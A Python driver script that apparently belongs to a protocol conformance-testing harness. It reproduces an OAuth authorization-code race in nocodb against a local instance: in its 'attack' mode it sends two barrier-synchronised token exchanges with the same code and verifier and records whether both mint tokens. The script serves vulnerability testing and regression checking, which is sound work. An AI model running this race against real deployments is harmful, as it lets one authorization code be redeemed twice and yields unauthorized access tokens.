#!/usr/bin/env python3
"""One MSC run of the nocodb OAuth race case (GHSA-8m7c-hf24-5g47 / CVE-2026-47386, requirement I14).
Setup out of band (not flow messages): sign in the super-admin, create a public PKCE OAuth client, and obtain an
authorization code via POST /api/v2/oauth/authorize (approved). Only the token exchange(s) are recorded through the
MSC proxy on the Client listener.
conforming: one authorization_code exchange. attack: two concurrent exchanges that present the SAME code+verifier
(the advisory race). On the affected release both mint a token (code redeemed twice); on the fixed release only one
does (atomic claimByCode).
usage: run_noco.py <jar> <refmodel> <label> <app_port> <mode> <n> <outdir>"""
import base64, hashlib, json, os, secrets, socket, subprocess, sys, threading, time
import urllib.error, urllib.request, urllib.parse
BARRIER=None
CL = 13061
EMAIL, PW = "admin@ex.com", "Password123!"

def call(op, url, data=None, headers=None):
    r = urllib.request.Request(url, data=data, headers=headers or {}, method="POST" if data is not None else "GET")
    try:
        x = op.open(r, timeout=60); return x.status, x.read().decode("utf8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf8", "replace")

def config(app_port):
    base = f"localhost:{app_port}"
    return {"protocol": "OIDC", "sessionId": "heavy1-nocodb", "webapp": "", "eventLog": "events.jsonl",
            "keepAnomalous": True, "defaultSource": "User-Agent", "listeners": {str(CL): "Client"},
            "endpoints": [{"actor": "AS", "host": base, "path": "/api/v2/oauth/token", "methods": ["POST"],
                           "contentTypes": ["application/x-www-form-urlencoded"]}],
            "labels": [{"label": "TokenRequest", "generic": "Request", "path": "/api/v2/oauth/token", "mandatoryParams": ["grant_type"]},
                       {"label": "TokenResponse", "generic": "Response", "path": "/api/v2/oauth/token", "mandatoryParams": ["access_token"]}],
            "redact": ["code", "access_token", "id_token", "refresh_token", "client_secret", "code_verifier", "token"],
            "metadata": ["grant_type", "code", "redirect_uri", "client_id", "code_verifier", "access_token",
                         "refresh_token", "token_type", "error", "error_description"]}

def port_open(p):
    s = socket.socket(); s.settimeout(0.3)
    try:
        s.connect(("127.0.0.1", p)); return True
    except OSError:
        return False
    finally:
        s.close()

def setup(app):
    direct = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    st, b = call(direct, f"http://localhost:{app}/api/v1/auth/user/signin",
                 json.dumps({"email": EMAIL, "password": PW}).encode(), {"Content-Type": "application/json"})
    tok = json.loads(b)["token"]
    st, b = call(direct, f"http://localhost:{app}/api/v2/internal/nc/nc?operation=oAuthClientCreate",
                 json.dumps({"client_name": "m", "client_type": "public", "redirect_uris": [f"http://localhost:{app}/cb"],
                             "allowed_grant_types": ["authorization_code", "refresh_token"]}).encode(),
                 {"xc-auth": tok, "Content-Type": "application/json"})
    cid = json.loads(b)["client_id"]
    return tok, cid

def get_code(app, tok, cid):
    direct = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    ver = base64.urlsafe_b64encode(secrets.token_bytes(40)).rstrip(b"=").decode()
    chal = base64.urlsafe_b64encode(hashlib.sha256(ver.encode()).digest()).rstrip(b"=").decode()
    st, b = call(direct, f"http://localhost:{app}/api/v2/oauth/authorize",
                 json.dumps({"client_id": cid, "redirect_uri": f"http://localhost:{app}/cb", "approved": True,
                             "code_challenge": chal, "code_challenge_method": "S256", "state": secrets.token_hex(10)}).encode(),
                 {"xc-auth": tok, "Content-Type": "application/json"})
    ru = json.loads(b)["redirect_url"]
    return urllib.parse.parse_qs(urllib.parse.urlparse(ru).query)["code"][0], ver

def token_req(app, cid, code, ver, out):
    body = urllib.parse.urlencode({"grant_type": "authorization_code", "code": code,
                                   "redirect_uri": f"http://localhost:{app}/cb", "code_verifier": ver, "client_id": cid})
    raw = ("POST http://localhost:%d/api/v2/oauth/token HTTP/1.1\r\n"
           "Host: localhost:%d\r\nContent-Type: application/x-www-form-urlencoded\r\n"
           "Content-Length: %d\r\nConnection: close\r\n\r\n%s" % (app, app, len(body.encode()), body)).encode()
    import socket as _s
    c = _s.create_connection(("127.0.0.1", CL), timeout=60)
    if BARRIER is not None:
        BARRIER.wait()
    c.sendall(raw)
    data = b""
    while True:
        chunk = c.recv(65536)
        if not chunk:
            break
        data += chunk
    c.close()
    head, _, bod = data.partition(b"\r\n\r\n")
    st = int(head.split(b" ")[1]) if b" " in head else 0
    try:
        j = json.loads(bod.decode("utf8", "replace").strip().splitlines()[-1]) if bod else {}
    except Exception:
        j = {}
    out.append([st, "token" if "access_token" in j else "no_token", j.get("error")])

def main():
    jar, refmodel, label, app, mode, n, outdir = sys.argv[1:8]
    jar = os.path.abspath(jar); refmodel = os.path.abspath(refmodel); app = int(app)
    run = os.path.join(outdir, f"{label}-{mode}-{n}")
    os.makedirs(run, exist_ok=True)
    tok, cid = setup(app)
    code, ver = get_code(app, tok, cid)
    model = json.load(open(refmodel))
    for c in model["constraints"]:
        if c["id"] in ("C1", "I1"):
            c["values"] = [f"http://localhost:{app}/cb"]
    json.dump(model, open(os.path.join(run, "model.json"), "w"), indent=1)
    json.dump(config(app), open(os.path.join(run, "config.json"), "w"), indent=1)
    log = open(os.path.join(run, "proxy.log"), "w")
    proxy = subprocess.Popen(["java", "-cp", jar, "eu.fbk.msclogger.StandaloneProxy", "config.json"], cwd=run, stdout=log, stderr=subprocess.STDOUT)
    steps = []
    try:
        for _ in range(150):
            if port_open(CL):
                break
            time.sleep(0.1)
        else:
            raise SystemExit("proxy did not start")
        if mode == "conforming":
            token_req(app, cid, code, ver, steps)
        else:
            global BARRIER
            BARRIER = threading.Barrier(2)
            outs = [[], []]
            ts = [threading.Thread(target=token_req, args=(app, cid, code, ver, outs[i])) for i in range(2)]
            for t in ts:
                t.start()
            for t in ts:
                t.join()
            steps = outs[0] + outs[1]
        json.dump({"mode": mode, "steps": steps}, open(os.path.join(run, "driver-summary.json"), "w"))
        time.sleep(1.0)
    finally:
        proxy.terminate(); proxy.wait(timeout=20); log.close()
        for _ in range(50):
            if not port_open(CL):
                break
            time.sleep(0.1)
    subprocess.run(["java", "-cp", jar, "eu.fbk.msclogger.conformance.Checker", "model.json", "events.jsonl", "--json", "checker-report.json"],
                   cwd=run, stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)
    rep = json.load(open(os.path.join(run, "checker-report.json")))[0]
    print(os.path.basename(run), steps, sorted({v["code"] for v in rep.get("violations", [])}),
          {c["id"]: c["status"] for c in rep["constraints"] if c["id"] == "I14"}, flush=True)

if __name__ == "__main__":
    main()
